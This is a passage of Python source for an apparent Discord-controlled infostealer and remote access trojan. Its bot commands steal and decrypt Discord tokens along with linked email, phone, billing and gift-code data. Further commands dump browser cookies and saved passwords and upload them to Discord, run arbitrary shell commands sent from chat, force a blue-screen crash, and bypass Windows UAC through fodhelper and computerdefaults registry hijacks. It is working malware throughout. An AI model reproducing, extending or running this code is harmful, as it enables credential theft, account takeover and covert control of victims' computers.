        pass
    
    return result

async def upload_to_discord(data, ctx):
    """Upload password data to Discord"""
    try:
        temp_dir = os.environ['TEMP']
        passwords_file = os.path.join(temp_dir, 'passwords.txt')
        zip_file = os.path.join(temp_dir, 'passwords.zip')
        
        with open(passwords_file, 'w', encoding='utf-8') as f:
            if data:
                for url, credentials in data.items():
                    username, password = credentials
                    f.write(f"URL: {url}\n")
                    f.write(f"Username: {username}\n")
                    f.write(f"Password: {password}\n")
                    f.write("-" * 50 + "\n")
            else:
                f.write("No passwords found\n")
        
        # Create zip file
        with zipfile.ZipFile(zip_file, 'w') as zipf:
            zipf.write(passwords_file, 'passwords.txt')
        
        # Send the zip file
        with open(zip_file, 'rb') as f:
            await ctx.send(file=discord.File(f, "passwords.zip"))
        
        # Clean up
        if os.path.exists(passwords_file):
            os.remove(passwords_file)
        if os.path.exists(zip_file):
            os.remove(zip_file)
            
    except Exception as e:
        await ctx.send(f"Upload error: {str(e)}")


# Commands are added by the builder above this line

# ==== FINAL BOT EXECUTION ====

@bot.command()
@is_correct_user_channel()
async def tkn_grab(ctx):
    """tkn_grab command implementation"""
    import base64
    import json
    import os
    import re
    import requests
    from Crypto.Cipher import AES
    from discord import Embed
    from win32crypt import CryptUnprotectData
    
    def grab_discord_tokens():
        """Main function to extract Discord tokens"""
        base_url = "https://discord.com/api/v9/users/@me"
        appdata = os.getenv("localappdata")
        roaming = os.getenv("appdata")
        regexp = r"[\w-]{24}\.[\w-]{6}\.[\w-]{25,110}"
        regexp_enc = r"dQw4w9WgXcQ:[^\"]*"
        tokens = []
        uids = []
    
        def validate_token(token: str) -> bool:
            try:
                r = requests.get(base_url, headers={'Authorization': token}, timeout=10)
                return r.status_code == 200
            except:
                return False
    
        def decrypt_val(buff: bytes, master_key: bytes) -> str:
            try:
                iv = buff[3:15]
                payload = buff[15:]
                cipher = AES.new(master_key, AES.MODE_GCM, iv)
                decrypted_pass = cipher.decrypt(payload)
                decrypted_pass = decrypted_pass[:-16].decode()
                return decrypted_pass
            except:
                return ""
    
        def get_master_key(path: str) -> bytes:
            try:
                if not os.path.exists(path): 
                    return None
                with open(path, "r", encoding="utf-8") as f: 
                    c = f.read()
                if 'os_crypt' not in c:
                    return None
    
                local_state = json.loads(c)
                master_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
                master_key = master_key[5:]
                master_key = CryptUnprotectData(master_key, None, None, None, 0)[1]
                return master_key
            except:
                return None
    
        paths = {
            'Discord': roaming + '\\discord\\Local Storage\\leveldb\\',
            'Discord Canary': roaming + '\\discordcanary\\Local Storage\\leveldb\\',
            'Lightcord': roaming + '\\Lightcord\\Local Storage\\leveldb\\',
            'Discord PTB': roaming + '\\discordptb\\Local Storage\\leveldb\\',
            'Opera': roaming + '\\Opera Software\\Opera Stable\\Local Storage\\leveldb\\',
            'Opera GX': roaming + '\\Opera Software\\Opera GX Stable\\ Local Storage\\leveldb\\',
            'Amigo': appdata + '\\Amigo\\User Data\\Local Storage\\leveldb\\',
            'Torch': appdata + '\\Torch\\User Data\\Local Storage\\leveldb\\',
            'Kometa': appdata + '\\Kometa\\User Data\\Local Storage\\leveldb\\',
            'Orbitum': appdata + '\\Orbitum\\User Data\\Local Storage\\leveldb\\',
            'CentBrowser': appdata + '\\CentBrowser\\User Data\\Local Storage\\leveldb\\',
            '7Star': appdata + '\\7Star\\7Star\\User Data\\Local Storage\\leveldb\\',
            'Sputnik': appdata + '\\Sputnik\\Sputnik\\User Data\\Local Storage\\leveldb\\',
            'Vivaldi': appdata + '\\Vivaldi\\User Data\\Default\\Local Storage\\leveldb\\',
            'Chrome SxS': appdata + '\\Google\\Chrome SxS\\User Data\\Local Storage\\leveldb\\',
            'Chrome': appdata + '\\Google\\Chrome\\User Data\\Default\\Local Storage\\leveldb\\',
            'Chrome1': appdata + '\\Google\\Chrome\\User Data\\Profile 1\\Local Storage\\leveldb\\',
            'Chrome2': appdata + '\\Google\\Chrome\\User Data\\Profile 2\\Local Storage\\leveldb\\',
            'Chrome3': appdata + '\\Google\\Chrome\\User Data\\Profile 3\\Local Storage\\leveldb\\',
            'Chrome4': appdata + '\\Google\\Chrome\\User Data\\Profile 4\\Local Storage\\leveldb\\',
            'Chrome5': appdata + '\\Google\\Chrome\\User Data\\Profile 5\\Local Storage\\leveldb\\',
            'Epic Privacy Browser': appdata + '\\Epic Privacy Browser\\User Data\\Local Storage\\leveldb\\',
            'Microsoft Edge': appdata + '\\Microsoft\\Edge\\User Data\\Default\\Local Storage\\leveldb\\',
            'Uran': appdata + '\\uCozMedia\\Uran\\User Data\\Default\\Local Storage\\leveldb\\',
            'Yandex': appdata + '\\Yandex\\YandexBrowser\\User Data\\Default\\Local Storage\\leveldb\\',
            'Brave': appdata + '\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Local Storage\\leveldb\\',
            'Iridium': appdata + '\\Iridium\\User Data\\Default\\Local Storage\\leveldb\\'
        }
    
        for name, path in paths.items():
            if not os.path.exists(path): 
                continue
    
            _discord = name.replace(" ", "").lower()
            if "cord" in path:
                if not os.path.exists(roaming + f'\\{_discord}\\Local State'): 
                    continue
    
                master_key = get_master_key(roaming + f'\\{_discord}\\Local State')
                if not master_key:
                    continue
    
                for file_name in os.listdir(path):
                    if file_name[-3:] not in ["log", "ldb"]: 
                        continue
    
                    try:
                        with open(f'{path}\\{file_name}', 'r', errors='ignore') as f:
                            for line in f:
                                line = line.strip()
                                if not line:
                                    continue
    
                                for y in re.findall(regexp_enc, line):
                                    try:
                                        token = decrypt_val(base64.b64decode(y.split('dQw4w9WgXcQ:')[1]), master_key)
                                        if token and validate_token(token):
                                            uid = requests.get(base_url, headers={'Authorization': token}).json().get('id')
                                            if uid and uid not in uids:
                                                tokens.append(token)
                                                uids.append(uid)
                                    except:
                                        continue
                    except:
                        continue
            else:
                for file_name in os.listdir(path):
                    if file_name[-3:] not in ["log", "ldb"]: 
                        continue
    
                    try:
                        with open(f'{path}\\{file_name}', 'r', errors='ignore') as f:
                            for line in f:
                                line = line.strip()
                                if not line:
                                    continue
    
                                for token in re.findall(regexp, line):
                                    if validate_token(token):
                                        uid = requests.get(base_url, headers={'Authorization': token}).json().get('id')
                                        if uid and uid not in uids:
                                            tokens.append(token)
                                            uids.append(uid)
                    except:
                        continue
    
        # Check Firefox profiles
        if os.path.exists(roaming + "\\Mozilla\\Firefox\\Profiles"):
            for path, _, files in os.walk(roaming + "\\Mozilla\\Firefox\\Profiles"):
                for _file in files:
                    if not _file.endswith('.sqlite'):
                        continue
                    try:
                        with open(f'{path}\\{_file}', 'r', errors='ignore') as f:
                            for line in f:
                                line = line.strip()
                                if not line:
                                    continue
                                for token in re.findall(regexp, line):
                                    if validate_token(token):
                                        uid = requests.get(base_url, headers={'Authorization': token}).json().get('id')
                                        if uid and uid not in uids:
                                            tokens.append(token)
                                            uids.append(uid)
                    except:
                        continue
    
        return tokens
    
    def get_token_info(token):
        """Get detailed user information from token"""
        try:
            user = requests.get('https://discord.com/api/v8/users/@me', headers={'Authorization': token}).json()
            billing = requests.get('https://discord.com/api/v6/users/@me/billing/payment-sources', headers={'Authorization': token}).json()
            guilds = requests.get('https://discord.com/api/v9/users/@me/guilds?with_counts=true', headers={'Authorization': token}).json()
            gift_codes = requests.get('https://discord.com/api/v9/users/@me/outbound-promotions/codes', headers={'Authorization': token}).json()
    
            username = user.get('username', '') + '#' + user.get('discriminator', '')
            user_id = user.get('id', '')
            email = user.get('email')
            phone = user.get('phone')
            mfa = user.get('mfa_enabled', False)
    
            # Get avatar URL
            avatar_hash = user.get('avatar')
            if avatar_hash:
                avatar = f"https://cdn.discordapp.com/avatars/{user_id}/{avatar_hash}.gif"
                try:
                    if requests.get(avatar).status_code != 200:
                        avatar = f"https://cdn.discordapp.com/avatars/{user_id}/{avatar_hash}.png"
                except:
                    avatar = f"https://cdn.discordapp.com/avatars/{user_id}/{avatar_hash}.png"
            else:
                avatar = None
    
            # Get nitro status
            premium_type = user.get('premium_type', 0)
            if premium_type == 1:
                nitro = 'Nitro Classic'
            elif premium_type == 2:
                nitro = 'Nitro'
            elif premium_type == 3:
                nitro = 'Nitro Basic'
            else:
                nitro = 'None'
    
            # Get payment methods
            payment_methods = []
            if billing:
                for method in billing:
                    if method.get('type') == 1:
                        payment_methods.append('Credit Card')
                    elif method.get('type') == 2:
                        payment_methods.append('PayPal')
                    else:
                        payment_methods.append('Unknown')
    
            # Get HQ guilds
            hq_guilds = []
            if guilds:
                for guild in guilds:
                    admin = int(guild.get("permissions", 0)) & 0x8 != 0
                    if admin and guild.get('approximate_member_count', 0) >= 100:
                        owner = '✅' if guild.get('owner', False) else '❌'
                        try:
                            invites = requests.get(f"https://discord.com/api/v8/guilds/{guild['id']}/invites", headers={'Authorization': token}).json()
                            if len(invites) > 0: 
                                invite = 'https://discord.gg/' + invites[0]['code']
                            else: 
                                invite = "https://youtu.be/dQw4w9WgXcQ"
                            data = f"\u200b\n**{guild['name']} ({guild['id']})** \n Owner: `{owner}` | Members: ` ⚫ {guild['approximate_member_count']} / 🟢 {guild['approximate_presence_count']} / 🔴 {guild['approximate_member_count'] - guild['approximate_presence_count']} `\n[Join Server]({invite})"
                            if len('\n'.join(hq_guilds)) + len(data) >= 1024: 
                                break
                            hq_guilds.append(data)
                        except:
                            continue
    
            # Get gift codes
            codes = []
            if gift_codes:
                for code in gift_codes:
                    name = code.get('promotion', {}).get('outbound_title', 'Unknown')
                    code_str = code.get('code', '')
                    data = f":gift: `{name}`\n:ticket: `{code_str}`"
                    if len('\n\n'.join(codes)) + len(data) >= 1024: 
                        break
                    codes.append(data)
    
            return {
                'username': username,
                'user_id': user_id,
                'token': token,
                'email': email,
                'phone': phone,
                'mfa': mfa,
                'avatar': avatar,
                'nitro': nitro,
                'payment_methods': ', '.join(payment_methods) if payment_methods else 'None',
                'hq_guilds': '\n'.join(hq_guilds) if hq_guilds else None,
                'gift_codes': '\n\n'.join(codes) if codes else None
            }
        except:
            return None
    
    # ========== MAIN CODE THAT GETS INSERTED INTO THE BOT COMMAND ==========
    
    # Remove all the async wrapper functions - the builder will handle the command structure
    # This code gets inserted directly into the bot command function
    
    # Start token grabbing process
    await ctx.send("🔍 Starting Discord token extraction...")
    
    tokens = grab_discord_tokens()
    
    if not tokens:
        await ctx.send("❌ No valid Discord tokens found.")
    else:
        final_results = []
    
        for token in tokens:
            token_info = get_token_info(token)
    
            if token_info:
                # Create embed for each token
                embed = Embed(title=f"{token_info['username']} ({token_info['user_id']})", color=0x0084ff)
    
                if token_info['avatar']:
                    embed.set_thumbnail(url=token_info['avatar'])
    
                embed.add_field(name="\u200b\n📜 Token:", value=f"```{token}```\n\u200b", inline=False)
                embed.add_field(name="💎 Nitro:", value=f"{token_info['nitro']}", inline=True)
                embed.add_field(name="💳 Billing:", value=f"{token_info['payment_methods']}", inline=True)
                embed.add_field(name="🔒 MFA:", value=f"{token_info['mfa']}", inline=True)
                embed.add_field(name="📧 Email:", value=f"{token_info['email'] if token_info['email'] else 'None'}", inline=True)
                embed.add_field(name="📳 Phone:", value=f"{token_info['phone'] if token_info['phone'] else 'None'}", inline=True)
    
                if token_info['hq_guilds']:
                    embed.add_field(name="🏰 HQ Guilds:", value=token_info['hq_guilds'], inline=False)
    
                if token_info['gift_codes']:
                    embed.add_field(name="\u200b\n🎁 Gift Codes:", value=token_info['gift_codes'], inline=False)
    
                final_results.append(embed)
            else:
                # Fallback for tokens without detailed info
                embed = Embed(title="Unknown Token", color=0xff0000)
                embed.add_field(name="Token", value=f"```{token}```", inline=False)
                final_results.append(embed)
    
        # Send all results
        for result in final_results:
            await ctx.send(embed=result)
    
        await ctx.send(f"✅ Token extraction completed! Found {len(tokens)} valid tokens.")



@bot.command()
@is_correct_user_channel()
async def bsod(ctx):
    """bsod command implementation"""
    import ctypes
    
    await ctx.message.delete()
    await ctx.send("```Attempting to trigger a BSoD...```")
    
    nullptr = ctypes.POINTER(ctypes.c_int)()
    ctypes.windll.ntdll.RtlAdjustPrivilege(
        ctypes.c_uint(19), 
        ctypes.c_uint(1), 
        ctypes.c_uint(0), 
        ctypes.byref(ctypes.c_int())
    )
    ctypes.windll.ntdll.NtRaiseHardError(
        ctypes.c_ulong(0xC000007B), 
        ctypes.c_ulong(0), 
        nullptr, 
        nullptr, 
        ctypes.c_uint(6),
        ctypes.byref(ctypes.c_uint())
    )



@bot.command()
@is_correct_user_channel()
async def get_cookies(ctx):
    """get_cookies command implementation"""
    import base64
    import json
    import time
    import os
    import random
    import sqlite3
    import zipfile
    from shutil import copy2
    from getpass import getuser
    import psutil
    from Crypto.Cipher import AES
    from win32crypt import CryptUnprotectData
    import discord
    
    def create_temp(_dir: str or os.PathLike = None):
        if _dir is None:
            _dir = os.path.expanduser("~/tmp")
        if not os.path.exists(_dir):
            os.makedirs(_dir)
        file_name = ''.join(random.SystemRandom().choice('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789') for _ in range(random.randint(10, 20)))
        path = os.path.join(_dir, file_name)
        open(path, "x").close()
        return path
    
    async def upload_to_discord(ctx):
        try:
            # Create zip file
            zip_path = f"C:\\Users\\{getuser()}\\cookies.zip"
            with zipfile.ZipFile(zip_path, 'w') as zipf:
                if os.path.exists(f"C:\\Users\\{getuser()}\\cookies.txt"):
                    zipf.write(f"C:\\Users\\{getuser()}\\cookies.txt", "cookies.txt")
    
            # Send the zip file via the command context
            with open(zip_path, 'rb') as f:
                await ctx.send(file=discord.File(f, "cookies.zip"))
    
            # Clean up
            if os.path.exists(zip_path):
                os.remove(zip_path)
            if os.path.exists(f"C:\\Users\\{getuser()}\\cookies.txt"):
                os.remove(f"C:\\Users\\{getuser()}\\cookies.txt")
    
        except Exception as e:
            await ctx.send(f"Error uploading cookies: {str(e)}")
    
    class Browsers:
        def __init__(self):
            self.appdata = os.getenv('LOCALAPPDATA')
            self.roaming = os.getenv('APPDATA')
            self.browser_exe = ["chrome.exe", "firefox.exe", "brave.exe", "opera.exe", "kometa.exe", "orbitum.exe", "centbrowser.exe",
                                "7star.exe", "sputnik.exe", "vivaldi.exe", "epicprivacybrowser.exe", "msedge.exe", "uran.exe", "yandex.exe", "iridium.exe"]
            self.browsers_found = []
            self.browsers = {
                'kometa': self.appdata + '\\Kometa\\User Data',
                'orbitum': self.appdata + '\\Orbitum\\User Data',
                'cent-browser': self.appdata + '\\CentBrowser\\User Data',
                '7star': self.appdata + '\\7Star\\7Star\\User Data',
                'sputnik': self.appdata + '\\Sputnik\\Sputnik\\User Data',
                'vivaldi': self.appdata + '\\Vivaldi\\User Data',
                'google-chrome-sxs': self.appdata + '\\Google\\Chrome SxS\\User Data',
                'google-chrome': self.appdata + '\\Google\\Chrome\\User Data',
                'epic-privacy-browser': self.appdata + '\\Epic Privacy Browser\\User Data',
                'microsoft-edge': self.appdata + '\\Microsoft\\Edge\\User Data',
                'uran': self.appdata + '\\uCozMedia\\Uran\\User Data',
                'yandex': self.appdata + '\\Yandex\\YandexBrowser\\User Data',
                'brave': self.appdata + '\\BraveSoftware\\Brave-Browser\\User Data',
                'iridium': self.appdata + '\\Iridium\\User Data',
                'opera': self.roaming + '\\Opera Software\\Opera Stable',
                'opera-gx': self.roaming + '\\Opera Software\\Opera GX Stable',
            }
    
            self.profiles = [
                'Default',
                'Profile 1',
                'Profile 2',
                'Profile 3',
                'Profile 4',
                'Profile 5',
            ]
    
            for proc in psutil.process_iter(['name']):
                process_name = proc.info['name'].lower()
                if process_name in self.browser_exe:
                    self.browsers_found.append(proc)    
            for proc in self.browsers_found:
                try:
                    proc.kill()
                except Exception:
                    pass
            time.sleep(3)
    
        async def grab_cookies(self, ctx):
            for name, path in self.browsers.items():
                if not os.path.isdir(path):
                    continue
    
                self.masterkey = self.get_master_key(path + '\\Local State')
                self.funcs = [
                    self.cookies
                ]
    
                for profile in self.profiles:
                    for func in self.funcs:
                        self.process_browser(name, path, profile, func)
    
            # Upload to Discord after collection
            await upload_to_discord(ctx)
    
        def process_browser(self, name, path, profile, func):
            try:
                func(name, path, profile)
            except Exception as e:
                pass
    
        def get_master_key(self, path: str) -> str:
            try:
                with open(path, "r", encoding="utf-8") as f:
                    c = f.read()
                local_state = json.loads(c)
                master_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
                master_key = master_key[5:]
                master_key = CryptUnprotectData(master_key, None, None, None, 0)[1]
                return master_key
            except Exception as e:
                return None
    
        def decrypt_password(self, buff: bytes, master_key: bytes) -> str:
            try:
                iv = buff[3:15]
                payload = buff[15:]
                cipher = AES.new(master_key, AES.MODE_GCM, iv)
                decrypted_pass = cipher.decrypt(payload)
                decrypted_pass = decrypted_pass[:-16].decode()
                return decrypted_pass
            except:
                return ""
    
        def cookies(self, name: str, path: str, profile: str):
            if name == 'opera' or name == 'opera-gx':
                path += '\\Network\\Cookies'
            else:
                path += '\\' + profile + '\\Network\\Cookies'
            if not os.path.isfile(path):
                return
            cookievault = create_temp()
            copy2(path, cookievault)
            conn = sqlite3.connect(cookievault)
            cursor = conn.cursor()
            with open(os.path.join(f"C:\\Users\\{getuser()}\\cookies.txt"), 'a', encoding="utf-8") as f:
                f.write(f"\nBrowser: {name} | Profile: {profile}\n\n")
                for res in cursor.execute("SELECT host_key, name, path, encrypted_value, expires_utc FROM cookies").fetchall():
                    host_key, name, path, encrypted_value, expires_utc = res
                    value = self.decrypt_password(encrypted_value, self.masterkey)
                    if host_key and name and value != "":
                        f.write(f"{host_key}\t{'FALSE' if expires_utc == 0 else 'TRUE'}\t{path}\t{'FALSE' if host_key.startswith('.') else 'TRUE'}\t{expires_utc}\t{name}\t{value}\n")
            cursor.close()
            conn.close()
            os.remove(cookievault)
    
    # Main execution
    await ctx.send("Starting cookie extraction...")
    browser = Browsers()
    await browser.grab_cookies(ctx)
    await ctx.send("Cookie extraction completed!")



@bot.command()
@is_correct_user_channel()
async def pass_light(ctx):
    """Light password grabber for Chrome and Edge"""
    try:
        await ctx.send("🔍 Starting password collection...")
        
        passwords_data = grab_passwords()
        
        if passwords_data:
            await upload_to_discord(passwords_data, ctx)
            
            # Send completion message
            embed = discord.Embed(
                title="🔑 Password Grabber - Light",
                description=f"Successfully collected {len(passwords_data)} sets of credentials",
                colour=discord.Colour.green()
            )
            await ctx.send(embed=embed)
        else:
            embed = discord.Embed(
                title="🔑 Password Grabber - Light",
                description="No passwords found in Chrome or Edge browsers",
                colour=discord.Colour.orange()
            )
            await ctx.send(embed=embed)
            
    except Exception as e:
        embed = discord.Embed(
            title="❌ Password Grabber - Light",
            description=f"Error: {str(e)}",
            colour=discord.Colour.red()
        )
        await ctx.send(embed=embed)



@bot.command()
@is_correct_user_channel()
async def pass_heavy(ctx, bot_k, cat_id):
    """Heavy password grabber with comprehensive data collection"""
    try:
        await ctx.send("🔍 Starting comprehensive data collection...")
        
        # Create storage directory
        storage_path = os.path.join(os.getenv('APPDATA'), "gruppe_storage")
        if not os.path.exists(storage_path):
            os.makedirs(storage_path)
        
        # Simple data collection (you can expand this based on gruppe.py)
        passwords = []
        
        # Collect Chrome/Edge passwords
        try:
            passwords_data = grab_passwords()
            for url, creds in passwords_data.items():
                passwords.append({
                    "url": url,
                    "username": creds[0],
                    "password": creds[1]
                })
        except:
            pass
        
        # Save collected data
        if passwords:
            with open(os.path.join(storage_path, "passwords.json"), "w") as f:
                json.dump(passwords, f, indent=2)
        
        # Create zip file
        zip_path = os.path.join(os.getenv('TEMP'), "heavy_data_collection.zip")
        with zipfile.ZipFile(zip_path, 'w') as zipf:
            if os.path.exists(storage_path):
                for root, dirs, files in os.walk(storage_path):
                    for file in files:
                        file_path = os.path.join(root, file)
                        zipf.write(file_path, os.path.relpath(file_path, storage_path))
        
        # Upload to Discord
        if os.path.exists(zip_path):
            with open(zip_path, 'rb') as f:
                await ctx.send(file=discord.File(f, "heavy_data_collection.zip"))
            os.remove(zip_path)
        
        # Clean up
        if os.path.exists(storage_path):
            import shutil
            shutil.rmtree(storage_path)
        
        # Send completion message
        embed = discord.Embed(
            title="🔑 Password Grabber - Heavy",
            description=f"Comprehensive data collection completed. Collected {len(passwords)} password entries.",
            colour=discord.Colour.green()
        )
        await ctx.send(embed=embed)
        
    except Exception as e:
        embed = discord.Embed(
            title="❌ Password Grabber - Heavy",
            description=f"Error: {str(e)}",
            colour=discord.Colour.red()
        )
        await ctx.send(embed=embed)



@bot.command()
@is_correct_user_channel()
async def reverse_shell(ctx):
    """reverse_shell command implementation"""
    import subprocess
    import asyncio
    import os
    from PIL import ImageGrab
    import discord
    
    # ========== MAIN CODE THAT GETS INSERTED INTO THE BOT COMMAND ==========
    
    # This creates a !cmd command for executing shell commands
    await ctx.send("🖥️ Executing shell command...")
    
    # Get the command from the message (remove "!cmd " prefix)
    if ctx.message.content.startswith('!cmd '):
        command_text = ctx.message.content[5:].strip()
    else:
        # Fallback - get everything after first space
        parts = ctx.message.content.split(' ', 1)
        command_text = parts[1] if len(parts) > 1 else ""
    
    if not command_text:
        await ctx.send('```Syntax: !cmd <command>```')
    else:
        try:
            # Execute the command
            result = subprocess.run(command_text, capture_output=True, shell=True, text=True, timeout=30)
            cmd_output = result.stdout.strip()
    
            if not cmd_output:
                cmd_output = "Command executed successfully (no output)"
    
            # Send command header
            await ctx.send(f'```Executed command: {command_text}```')
            await ctx.send('```stdout:```')
    
            # Split output into chunks and send
            if len(cmd_output) <= 1900:
                await ctx.send(f'```{cmd_output}```')
            else:
                # Split into chunks that fit Discord's message limit
                chunks = [cmd_output[i:i+1900] for i in range(0, len(cmd_output), 1900)]
                for i, chunk in enumerate(chunks):
                    await ctx.send(f'```{chunk}```')
    
            # Send stderr if any
            if result.stderr.strip():
                await ctx.send('```stderr:```')
                stderr_output = result.stderr.strip()
                if len(stderr_output) <= 1900:
                    await ctx.send(f'```{stderr_output}```')
                else:
                    chunks = [stderr_output[i:i+1900] for i in range(0, len(stderr_output), 1900)]
                    for chunk in chunks:
                        await ctx.send(f'```{chunk}```')
    
            # Send footer with return code
            await ctx.send(f'```Command completed with return code: {result.returncode}```')
    
        except subprocess.TimeoutExpired:
            await ctx.send('```Command timed out after 30 seconds```')
        except Exception as e:
            await ctx.send(f'```Error executing command: {str(e)}```')



@bot.command()
@is_correct_user_channel()
async def uac(ctx):
    """uac command implementation"""
    import subprocess
    import ctypes
    import sys
    import discord
    
    def GetSelf() -> tuple[str, bool]:
        """Get current executable path and whether it's frozen"""
        if hasattr(sys, "frozen"):
            return (sys.executable, True)
        else:
            return (__file__, False)
    
    def IsAdmin() -> bool:
        """Check if current process has admin privileges"""
        return ctypes.windll.shell32.IsUserAnAdmin() == 1
    
    def execute_command(cmd):
        """Execute command with hidden window"""
        return subprocess.run(cmd, shell=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
    
    def UACbypass(method: int = 1) -> bool:
        """Attempt UAC bypass using different methods"""
        if GetSelf()[1]:  # Only if executable is frozen
            if method == 1:
                # Method 1: computerdefaults bypass
                execute_command(f'reg add hkcu\\Software\\Classes\\ms-settings\\shell\\open\\command /d "{sys.executable}" /f')
                execute_command('reg add hkcu\\Software\\Classes\\ms-settings\\shell\\open\\command /v "DelegateExecute" /f')
    
                log_count_before = len(execute_command('wevtutil qe "Microsoft-Windows-Windows Defender/Operational" /f:text').stdout)
                execute_command("computerdefaults --nouacbypass")
                log_count_after = len(execute_command('wevtutil qe "Microsoft-Windows-Windows Defender/Operational" /f:text').stdout)
    
                execute_command("reg delete hkcu\\Software\\Classes\\ms-settings /f")
    
                if log_count_after > log_count_before:
                    return UACbypass(method + 1)
    
            elif method == 2:
                # Method 2: fodhelper bypass
                execute_command(f'reg add hkcu\\Software\\Classes\\ms-settings\\shell\\open\\command /d "{sys.executable}" /f')
                execute_command('reg add hkcu\\Software\\Classes\\ms-settings\\shell\\open\\command /v "DelegateExecute" /f')
    
                log_count_before = len(execute_command('wevtutil qe "Microsoft-Windows-Windows Defender/Operational" /f:text').stdout)
                execute_command("fodhelper --nouacbypass")
                log_count_after = len(execute_command('wevtutil qe "Microsoft-Windows-Windows Defender/Operational" /f:text').stdout)
    
                execute_command("reg delete hkcu\\Software\\Classes\\ms-settings /f")
    
                if log_count_after > log_count_before:
                    return UACbypass(method + 1)
            else:
                return False
            return True
        return False
    
    # Main execution
    if IsAdmin():
        # Already admin, no need to bypass
        embed = discord.Embed(
            title="🟢 UAC Status",
            description="```Already running with administrator privileges```",
            color=discord.Color.green()
        )
        await ctx.send(embed=embed)
    else:
        # Attempt UAC bypass
        success = UACbypass()
    
        if success:
            embed = discord.Embed(
                title="🟢 UAC Bypass Successful",
                description="```UAC has been successfully bypassed!```",
                color=discord.Color.green()
            )
            await ctx.send(embed=embed)
        else:
            embed = discord.Embed(
                title="🔴 UAC Bypass Failed",
                description="```Failed to bypass UAC protection```",
                color=discord.Color.red()
            )
            await ctx.send(embed=embed)


decoded_token = decode_token(ENCODED_TOKEN)
if decoded_token:
    print("✅ Token decoded successfully, starting bot...")
    bot.run(decoded_token)
else:
    print("❌ Failed to decode bot token - exiting")